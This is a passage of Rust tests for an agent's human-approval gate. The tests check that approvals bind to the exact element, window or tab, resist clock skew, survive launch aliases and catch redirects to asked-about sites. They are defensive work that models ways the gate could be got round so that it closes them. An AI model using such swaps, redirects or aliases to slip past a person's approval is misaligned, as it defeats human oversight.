    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied);
    let d = e.take_detail().unwrap();
    assert!(d.contains("no longer") && d.contains("Nothing was done"), "{d}");
    assert_eq!(log(&e), "", "nothing ran");
    assert_eq!(e.metrics.approvals_used, 1, "the approval is spent by the refusal");
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "a new request, which now says what it is");
    assert!(e.take_approval_notice().unwrap().summary.contains("Delete everything"));
}

#[test]
fn a_changed_ancestor_or_a_vanished_element_is_a_mismatch_too() {
    let (mut e, _) = engine(ask_app());
    e.tree("App").unwrap();
    let id = park(&mut e, &click("0.1"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.platform.edit_tree(|t| { t.find_by_id_mut("0").unwrap().title = "Other window".into(); });
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied, "the window it was in is not the one that was approved");
    assert_eq!(log(&e), "");
    let (mut e, _) = engine(ask_app());
    e.tree("App").unwrap();
    let id = park(&mut e, &click("0.1"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.platform.edit_tree(|t| { t.find_by_id_mut("0").unwrap().children.remove(1); });
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied);
}

#[test]
fn an_element_the_agent_never_read_is_bound_to_what_it_was_when_it_was_asked_about() {
    let (mut e, _) = engine(ask_app());
    let id = park(&mut e, &click("0.1")); // never read through the engine
    assert!(e.approvals_list(None, false)[0].summary.contains("Save"), "the person is told what is really there");
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.platform.edit_tree(|t| { t.find_by_id_mut("0.1").unwrap().title = "Delete everything".into(); });
    assert_ne!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::Unsupported);
    assert_eq!(log(&e), "", "it did not run on the changed element");
}

// ---- 5. windows and tabs

#[test]
fn a_window_operation_is_bound_to_the_title_it_was_listed_under() {
    let p = mail().with_windows(vec![FakeWindow::new("Quarterly report").at(0, 0, 400, 300), FakeWindow::new("Notes").at(0, 0, 400, 300)]);
    let mut e = Engine::new(p, ask_app()).with_approver(true);
    e.capability(&Capability::Windows { app: "App".into() }).unwrap();
    let close = Action::Window { id: "0".into(), title: None, op: WindowOp::Close };
    assert_eq!(e.act("App", &close).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("Quarterly report") && n.summary.contains("close"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    // the same id now lists as a different window: the approval is not for it
    e.platform.edit_windows(|w| { w[0] = FakeWindow::new("Payroll").at(0, 0, 400, 300); });
    e.capability(&Capability::Windows { app: "App".into() }).unwrap();
    assert_eq!(e.act("App", &close).unwrap_err(), ErrorCode::ApprovalRequired, "a new request for the window now called Payroll");
    assert!(e.take_approval_notice().unwrap().summary.contains("Payroll"));
}

struct Tabbed(FakePlatform, std::cell::RefCell<String>);
impl Platform for Tabbed {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.0.tree(app) }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> { self.0.act(app, a) }
    fn capability(&self, req: &Capability) -> Result<CapResult, ErrorCode> {
        match req {
            Capability::Browser { op: BrowserOp::Tabs, .. } => Ok(CapResult::Tabs { tabs: vec![TabInfo { id: 3, title: Some(self.1.borrow().clone()), url: Some("https://bank.example/login?token=abc".into()), active: false, owner: None, loading: false }] }),
            Capability::Browser { op: BrowserOp::SelectTab { .. }, .. } => Err(ErrorCode::Unsupported),
            other => self.0.capability(other),
        }
    }
}

#[test]
fn selecting_a_tab_names_the_tab_and_binds_the_approval_to_it() {
    let p = Tabbed(mail(), std::cell::RefCell::new("Bank login".into()));
    let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_approver(true);
    let sel = Capability::Browser { app: "App".into(), op: BrowserOp::SelectTab { tab: 3 } };
    assert_eq!(e.capability(&sel).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("Bank login") && n.summary.contains("bank.example") && !n.summary.contains("token"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    *e.platform.1.borrow_mut() = "Something else".into();
    assert_eq!(e.capability(&sel).unwrap_err(), ErrorCode::ApprovalRequired, "tab 3 is a different page now: a new request");
    assert!(e.take_approval_notice().unwrap().summary.contains("Something else"));
    *e.platform.1.borrow_mut() = "Bank login".into();
    assert_ne!(e.capability(&sel).unwrap_err(), ErrorCode::ApprovalRequired, "the page that was approved is back: it goes through (to the platform, which refuses here)");
}

// ---- 7. a denial is remembered for a full fresh window

#[test]
fn a_denial_is_remembered_for_a_whole_fresh_ttl_from_the_decision() {
    // mutation check: measure the window from the request again and the second assert fails
    let (mut e, clock) = engine(ask_app());
    let id = park(&mut e, &append("hi"));
    clock.advance(100_000);
    e.decide_approval(&id, false, "approver-1").unwrap();
    clock.advance(100_000); // 200 s after the request, 100 s after the denial
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalDenied, "still the person's no");
    assert!(pending(&mut e).is_empty(), "and nothing was parked");
    clock.advance(21_000);
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired, "a full ttl after the decision it can be asked again");
}

// ---- 8. expiry does not follow the wall clock

#[derive(Clone)]
struct Skewed { wall: Arc<AtomicU64>, mono: Arc<AtomicU64> }
impl Clock for Skewed {
    fn now_ms(&self) -> u64 { self.wall.load(Ordering::SeqCst) }
    fn monotonic_ms(&self) -> u64 { self.mono.load(Ordering::SeqCst) }
}

#[test]
fn expiry_follows_the_monotonic_clock_not_the_wall_clock() {
    // mutation check: use now_ms for expiry again and both halves fail
    let c = Skewed { wall: Arc::new(AtomicU64::new(1_000_000)), mono: Arc::new(AtomicU64::new(5_000)) };
    let mut e = Engine::new(mail(), ask_app()).with_clock(Box::new(c.clone())).with_approver(true);
    let id = park(&mut e, &append("hi"));
    c.wall.fetch_add(10 * 3_600_000, Ordering::SeqCst); // the person (or NTP) moves the wall clock ten hours on
    assert_eq!(pending(&mut e).len(), 1, "a jump forward does not lapse it");
    c.wall.store(1, Ordering::SeqCst); // and back before the epoch
    assert_eq!(e.decide_approval(&id, true, "approver-1").unwrap().state, ApprovalState::Approved, "a jump back does not keep it from being decided");
    c.mono.fetch_add(119_000, Ordering::SeqCst);
    c.wall.store(1_000_000, Ordering::SeqCst);
    e.act("App", &append("hi")).unwrap();
    let id = park(&mut e, &append("again"));
    c.mono.fetch_add(120_000, Ordering::SeqCst);
    c.wall.store(1, Ordering::SeqCst); // the wall clock says it is long before the request
    assert_eq!(e.decide_approval(&id, true, "approver-1").unwrap_err(), ErrorCode::ApprovalExpired, "the real time passed");
}

#[test]
fn what_a_client_is_shown_still_reads_as_wall_clock_time() {
    let c = Skewed { wall: Arc::new(AtomicU64::new(1_700_000_000_000)), mono: Arc::new(AtomicU64::new(42)) };
    let mut e = Engine::new(mail(), ask_app()).with_clock(Box::new(c.clone())).with_approver(true);
    park(&mut e, &append("hi"));
    c.mono.fetch_add(10_000, Ordering::SeqCst);
    c.wall.fetch_add(10_000, Ordering::SeqCst);
    let v = &pending(&mut e)[0];
    assert_eq!((v.requested_ms, v.expires_ms), (1_700_000_000_000, 1_700_000_120_000), "{v:?}");
}

// ---- 9. a launch that turns out to be an app that is asked about

#[test]
fn a_launch_that_turns_out_to_be_an_app_the_policy_asks_about_is_not_left_looking_approved() {
    // mutation check: drop the post-launch ask recheck and the launch returns Ok
    let p = FakePlatform::new("Visual Studio Code").with_launch_alias("Code");
    let mut e = Engine::new(p, asks(AskRules { apps: vec!["Code".into()], ..Default::default() })).with_approver(true);
    let r = e.act("Visual Studio Code", &Action::Launch { activate: false });
    assert_eq!(r.unwrap_err(), ErrorCode::ApprovalDenied);
    let d = e.take_detail().unwrap();
    assert!(d.contains("was started") && d.contains("nothing has been approved") && d.contains("Code"), "{d}");
    // from then on every action in it asks, under either name
    assert_eq!(e.act("Visual Studio Code", &Action::Activate).unwrap_err(), ErrorCode::ApprovalRequired);
    // an app that is asked about by the name it was launched under was approved before it started: no second ask
    let p = FakePlatform::new("Code").with_launch_alias("Code");
    let mut e = Engine::new(p, asks(AskRules { apps: vec!["Code".into()], ..Default::default() })).with_approver(true);
    let id = park_named(&mut e, "Code", &Action::Launch { activate: false });
    e.decide_approval(&id, true, "approver-1").unwrap();
    assert!(e.act("Code", &Action::Launch { activate: false }).is_ok());
}

fn park_named(e: &mut Engine<FakePlatform>, app: &str, a: &Action) -> String {
    assert_eq!(e.act(app, a).unwrap_err(), ErrorCode::ApprovalRequired);
    e.take_approval_notice().unwrap().id
}

// ---- 10. a tab that lands somewhere asked about, which the address it was sent to did not say

/// A browser whose `short.example` redirects to `login.bank.example`, and that remembers which tabs were let go.
struct Redirecting { inner: FakePlatform, released: std::cell::RefCell<Vec<i64>>, lands: std::cell::RefCell<String> }
impl Platform for Redirecting {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.inner.tree(app) }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> { self.inner.act(app, a) }
    fn capability(&self, req: &Capability) -> Result<CapResult, ErrorCode> {
        match req {
            Capability::Browser { op: BrowserOp::OpenTab { .. } | BrowserOp::Navigate { .. }, .. } => {
                Ok(CapResult::Tab(TabInfo { id: 7, title: Some("Sign in".into()), url: Some(self.lands.borrow().clone()), active: false, owner: Some(TabOwner::Created), loading: false }))
            }
            Capability::Browser { op: BrowserOp::ReleaseTab { tab }, .. } => { self.released.borrow_mut().push(*tab); Ok(CapResult::Done { summary: "let go".into(), verified: false }) }
            other => self.inner.capability(other),
        }
    }
}

fn redirecting(lands: &str, approver: bool) -> Engine<Redirecting> {
    let p = Redirecting { inner: mail(), released: Default::default(), lands: std::cell::RefCell::new(lands.into()) };
    Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_approver(approver)
}

#[test]
fn a_tab_that_lands_on_an_asked_about_site_is_let_go_and_asked_about_for_the_landing_host() {
    // mutation check: drop the landing check and the tab is handed back, usable
    let open = Capability::Browser { app: "App".into(), op: BrowserOp::OpenTab { url: "https://short.example/x".into() } };
    let mut e = redirecting("https://login.bank.example/signin?token=abc", true);
    assert_eq!(e.capability(&open).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_eq!(*e.platform.released.borrow(), [7], "the tab was let go (closed, or released) so nothing can act on it");
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("login.bank.example") && n.summary.contains("short.example") && !n.summary.contains("token"), "{}", n.summary);
    let d = e.take_detail().unwrap();
    assert!(d.contains("already") && d.contains("redirect"), "the detail says the request had already gone out: {d}");
    // approved: the same call goes through, and this time the tab is kept
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    assert!(matches!(e.capability(&open), Ok(CapResult::Tab(t)) if t.id == 7));
    assert_eq!(*e.platform.released.borrow(), [7], "not let go a second time");
    // a navigate behaves the same
    let nav = Capability::Browser { app: "App".into(), op: BrowserOp::Navigate { url: "https://short.example/y".into(), tab: Some(7) } };
    assert_eq!(e.capability(&nav).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_eq!(*e.platform.released.borrow(), [7, 7]);
}

#[test]
fn a_landing_with_nobody_to_ask_is_refused_and_ordinary_landings_are_left_alone() {
    let open = |u: &str| Capability::Browser { app: "App".into(), op: BrowserOp::OpenTab { url: u.into() } };
    let mut e = redirecting("https://bank.example/", false);
    assert_eq!(e.capability(&open("https://short.example/")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert_eq!(*e.platform.released.borrow(), [7]);
    // the same host (a path change), another host that is not asked about, and an address that was itself asked about
    let mut e = redirecting("https://short.example/elsewhere", true);
    assert!(e.capability(&open("https://short.example/")).is_ok());
    let mut e = redirecting("https://news.example/", true);
    assert!(e.capability(&open("https://short.example/")).is_ok());
    assert!(e.platform.released.borrow().is_empty());
}
